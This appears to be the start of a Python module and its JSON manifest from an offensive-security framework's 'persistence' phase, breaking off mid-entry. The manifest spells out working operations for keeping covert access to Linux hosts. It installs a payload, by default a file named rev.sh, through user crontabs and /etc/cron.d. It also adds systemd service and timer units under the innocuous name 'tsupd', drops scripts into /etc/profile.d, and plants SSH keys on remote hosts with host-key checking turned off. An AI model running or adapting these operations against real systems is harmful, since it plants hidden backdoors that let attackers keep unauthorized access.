#!/usr/bin/env python3
import hashlib
import json
import os
import re
import shutil
import subprocess
import sys
import time
import urllib.parse

VERSION = "1.0.0"
PHASE = {"id": "persistence", "name": "Persistence", "order": 9}
RUNNER = "script"
BINARY = "phases/persistence/persistence.py"

MANIFEST = json.loads(r'''
{
  "schema": 1,
  "phase": {
    "id": "persistence",
    "name": "Persistence",
    "order": 9
  },
  "capabilities": [
    {
      "id": "persistence.cron-persistence",
      "phase": "persistence",
      "label": "CRON PERSISTENCE",
      "summary": "Establish scheduled-task persistence via cron on Linux targets",
      "risk": "R2",
      "noise": "low",
      "mitre": [
        "T1543",
        "T1547"
      ],
      "platforms": [
        "linux",
        "windows"
      ],
      "privileges": [
        "user"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 600,
      "opsec_safe": true,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "persistence:record"
      ],
      "inputs": [
        {
          "key": "payload",
          "type": "file",
          "required": false,
          "default": "{artifacts}/rev.sh"
        },
        {
          "key": "name",
          "type": "text",
          "required": false,
          "default": "tsupd"
        }
      ],
      "operations": [
        {
          "name": "User Cron Install",
          "label": "User Cron Install",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_cron_persistence_user_cron_install_crontab.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "crontab",
          "args": [
            "{payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "User Cron Verify",
          "label": "User Cron Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_cron_persistence_user_cron_verify_crontab.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "crontab",
          "args": [
            "-l"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Cron Dropin Install",
          "label": "Cron Dropin Install",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_cron_persistence_cron_dropin_install_cp.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "cp",
          "args": [
            "{payload}",
            "/etc/cron.d/{name}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Cron Dropin Verify",
          "label": "Cron Dropin Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_cron_persistence_cron_dropin_verify_cat.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "cat",
          "args": [
            "/etc/cron.d/{name}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Payload Executable",
          "label": "Payload Executable",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_cron_persistence_payload_executable_chmod.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "chmod",
          "args": [
            "+x",
            "{payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Cron Spool Inventory",
          "label": "Cron Spool Inventory",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_cron_persistence_cron_spool_inventory_ls.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "ls",
          "args": [
            "-la",
            "/var/spool/cron/crontabs/",
            "/etc/cron.d/"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Cron Service Verify",
          "label": "Cron Service Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_cron_persistence_cron_service_verify_systemctl.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "systemctl",
          "args": [
            "status",
            "cron",
            "--no-pager"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Cron Execution Log",
          "label": "Cron Execution Log",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_cron_persistence_cron_execution_log_journalctl.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "journalctl",
          "args": [
            "-u",
            "cron",
            "-n",
            "30",
            "--no-pager"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Cron Artifact Hunt",
          "label": "Cron Artifact Hunt",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_cron_persistence_cron_artifact_hunt_grep.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "grep",
          "args": [
            "-r",
            "{name}",
            "/etc/",
            "/var/spool/cron/"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Cron Teardown",
          "label": "Cron Teardown",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_cron_persistence_cron_teardown_crontab.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "crontab",
          "args": [
            "-r"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Cron Process Verify",
          "label": "Cron Process Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_cron_persistence_cron_process_verify_ps.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "ps",
          "args": [
            "aux"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Dropin Perms Verify",
          "label": "Dropin Perms Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_cron_persistence_dropin_perms_verify_stat.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "stat",
          "args": [
            "-c",
            "%a %U %G %n",
            "/etc/cron.d/{name}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        }
      ]
    },
    {
      "id": "persistence.systemd-persistence",
      "phase": "persistence",
      "label": "SYSTEMD PERSISTENCE",
      "summary": "Install systemd service and timer persistence units",
      "risk": "R2",
      "noise": "low",
      "mitre": [
        "T1543",
        "T1547"
      ],
      "platforms": [
        "linux",
        "windows"
      ],
      "privileges": [
        "user"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 600,
      "opsec_safe": true,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "persistence:record"
      ],
      "inputs": [
        {
          "key": "payload",
          "type": "file",
          "required": true
        },
        {
          "key": "name",
          "type": "text",
          "required": false,
          "default": "tsupd"
        }
      ],
      "operations": [
        {
          "name": "Unit Install",
          "label": "Unit Install",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_systemd_persistence_unit_install_cp.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "cp",
          "args": [
            "{name}.service",
            "/etc/systemd/system/{name}.service"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Daemon Reload",
          "label": "Daemon Reload",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_systemd_persistence_daemon_reload_systemctl.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "systemctl",
          "args": [
            "daemon-reload"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Service Enable",
          "label": "Service Enable",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_systemd_persistence_service_enable_systemctl.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "systemctl",
          "args": [
            "enable",
            "{name}.service"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Service Start",
          "label": "Service Start",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_systemd_persistence_service_start_systemctl.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "systemctl",
          "args": [
            "start",
            "{name}.service"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Service Status",
          "label": "Service Status",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_systemd_persistence_service_status_systemctl.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "systemctl",
          "args": [
            "status",
            "{name}.service",
            "--no-pager"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Timer Install",
          "label": "Timer Install",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_systemd_persistence_timer_install_cp.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "cp",
          "args": [
            "{name}.timer",
            "/etc/systemd/system/{name}.timer"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Timer Enable",
          "label": "Timer Enable",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_systemd_persistence_timer_enable_systemctl.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "systemctl",
          "args": [
            "enable",
            "--now",
            "{name}.timer"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Timer List Verify",
          "label": "Timer List Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_systemd_persistence_timer_list_verify_systemctl.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "systemctl",
          "args": [
            "list-timers",
            "--all",
            "--no-pager"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "User Unit Enable",
          "label": "User Unit Enable",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_systemd_persistence_user_unit_enable_systemctl.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "systemctl",
          "args": [
            "--user",
            "enable",
            "{name}.service"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Unit Log Verify",
          "label": "Unit Log Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_systemd_persistence_unit_log_verify_journalctl.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "journalctl",
          "args": [
            "-u",
            "{name}.service",
            "-n",
            "30",
            "--no-pager"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Service Teardown",
          "label": "Service Teardown",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_systemd_persistence_service_teardown_systemctl.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "systemctl",
          "args": [
            "disable",
            "--now",
            "{name}.service"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Unit Content Verify",
          "label": "Unit Content Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_systemd_persistence_unit_content_verify_cat.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "cat",
          "args": [
            "/etc/systemd/system/{name}.service"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        }
      ]
    },
    {
      "id": "persistence.shell-profile-persistence",
      "phase": "persistence",
      "label": "SHELL PROFILE PERSISTENCE",
      "summary": "Hook shell startup files for trigger-on-login persistence",
      "risk": "R2",
      "noise": "low",
      "mitre": [
        "T1543",
        "T1547"
      ],
      "platforms": [
        "linux",
        "windows"
      ],
      "privileges": [
        "user"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 600,
      "opsec_safe": true,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "persistence:record"
      ],
      "inputs": [
        {
          "key": "payload",
          "type": "file",
          "required": true
        },
        {
          "key": "user",
          "type": "text",
          "required": false,
          "default": "root"
        }
      ],
      "operations": [
        {
          "name": "Bashrc Hook Test",
          "label": "Bashrc Hook Test",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_shell_profile_persistence_bashrc_hook_test_bash.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "user",
              "type": "text",
              "required": false,
              "default": "",
              "help": "user"
            }
          ],
          "runner": "script",
          "binary": "bash",
          "args": [
            "-c",
            "printf \"test\" >> /tmp/hook_test"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Bashrc Existing Hooks",
          "label": "Bashrc Existing Hooks",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_shell_profile_persistence_bashrc_existing_hooks_grep.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "user",
              "type": "text",
              "required": false,
              "default": "",
              "help": "user"
            }
          ],
          "runner": "script",
          "binary": "grep",
          "args": [
            "-c",
            "export|source|exec",
            "/home/{user}/.bashrc"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Profile Script Install",
          "label": "Profile Script Install",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_shell_profile_persistence_profile_script_install_cp.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "user",
              "type": "text",
              "required": false,
              "default": "",
              "help": "user"
            }
          ],
          "runner": "script",
          "binary": "cp",
          "args": [
            "{payload}",
            "/etc/profile.d/{user}-tsupd.sh"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Profile Dir Verify",
          "label": "Profile Dir Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_shell_profile_persistence_profile_dir_verify_ls.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "user",
              "type": "text",
              "required": false,
              "default": "",
              "help": "user"
            }
          ],
          "runner": "script",
          "binary": "ls",
          "args": [
            "-la",
            "/etc/profile.d/"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Login Shell Trigger Test",
          "label": "Login Shell Trigger Test",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_shell_profile_persistence_login_shell_trigger_test_bash.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "user",
              "type": "text",
              "required": false,
              "default": "",
              "help": "user"
            }
          ],
          "runner": "script",
          "binary": "bash",
          "args": [
            "-lc",
            "id"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Bashrc Dump",
          "label": "Bashrc Dump",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_shell_profile_persistence_bashrc_dump_cat.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "user",
              "type": "text",
              "required": false,
              "default": "",
              "help": "user"
            }
          ],
          "runner": "script",
          "binary": "cat",
          "args": [
            "/home/{user}/.bashrc"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Bash Profile Dump",
          "label": "Bash Profile Dump",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_shell_profile_persistence_bash_profile_dump_cat.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "user",
              "type": "text",
              "required": false,
              "default": "",
              "help": "user"
            }
          ],
          "runner": "script",
          "binary": "cat",
          "args": [
            "/home/{user}/.bash_profile"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Bash Logout Dump",
          "label": "Bash Logout Dump",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_shell_profile_persistence_bash_logout_dump_cat.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "user",
              "type": "text",
              "required": false,
              "default": "",
              "help": "user"
            }
          ],
          "runner": "script",
          "binary": "cat",
          "args": [
            "/home/{user}/.bash_logout"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Zshrc Hook Check",
          "label": "Zshrc Hook Check",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_shell_profile_persistence_zshrc_hook_check_grep.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "user",
              "type": "text",
              "required": false,
              "default": "",
              "help": "user"
            }
          ],
          "runner": "script",
          "binary": "grep",
          "args": [
            "-c",
            "source|exec",
            "/home/{user}/.zshrc"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Writable Profile Sweep",
          "label": "Writable Profile Sweep",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_shell_profile_persistence_writable_profile_sweep_find.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "user",
              "type": "text",
              "required": false,
              "default": "",
              "help": "user"
            }
          ],
          "runner": "script",
          "binary": "find",
          "args": [
            "/etc/profile.d/",
            "/home/",
            "-writable",
            "-type",
            "f"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Hook Perms Verify",
          "label": "Hook Perms Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_shell_profile_persistence_hook_perms_verify_stat.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "user",
              "type": "text",
              "required": false,
              "default": "",
              "help": "user"
            }
          ],
          "runner": "script",
          "binary": "stat",
          "args": [
            "-c",
            "%a %U %G %n",
            "/etc/profile.d/{user}-tsupd.sh"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Hook Dry Run",
          "label": "Hook Dry Run",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_shell_profile_persistence_hook_dry_run_bash.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "user",
              "type": "text",
              "required": false,
              "default": "",
              "help": "user"
            }
          ],
          "runner": "script",
          "binary": "bash",
          "args": [
            "-n",
            "/etc/profile.d/{user}-tsupd.sh"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        }
      ]
    },
    {
      "id": "persistence.ssh-authorized-keys",
      "phase": "persistence",
      "label": "SSH AUTHORIZED KEYS",
      "summary": "Plant and verify SSH key-based persistence",
      "risk": "R2",
      "noise": "low",
      "mitre": [
        "T1543",
        "T1547"
      ],
      "platforms": [
        "linux",
        "windows"
      ],
      "privileges": [
        "user"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 600,
      "opsec_safe": true,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "persistence:record"
      ],
      "inputs": [
        {
          "key": "rhost",
          "type": "target",
          "required": true
        },
        {
          "key": "username",
          "type": "username",
          "required": true
        },
        {
          "key": "key",
          "type": "file",
          "required": false,
          "default": "/root/.ssh/id_ed25519.pub"
        }
      ],
      "operations": [
        {
          "name": "Key Plant",
          "label": "Key Plant",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_ssh_authorized_keys_key_plant_ssh.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "key",
              "type": "text",
              "required": false,
              "default": "",
              "help": "key"
            }
          ],
          "runner": "script",
          "binary": "ssh",
          "args": [
            "-o",
            "StrictHostKeyChecking=no",
            "{username}@{rhost}",
            "mkdir -p ~/.ssh && chmod 700 ~/.ssh && cat >> ~/.ssh/authorized_keys && chmod 600 ~/.ssh/authorized_keys"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Key Auth Verify",
          "label": "Key Auth Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_ssh_authorized_keys_key_auth_verify_ssh.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "key",
              "type": "text",
              "required": false,
              "default": "",
              "help": "key"
            }
          ],
          "runner": "script",
          "binary": "ssh",
          "args": [
            "-i",
            "{key}",
            "-o",
            "BatchMode=yes",
            "-o",
            "StrictHostKeyChecking=no",
            "{username}@{rhost}",
            "id"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Root Key Plant",
          "label": "Root Key Plant",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_ssh_authorized_keys_root_key_plant_ssh.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
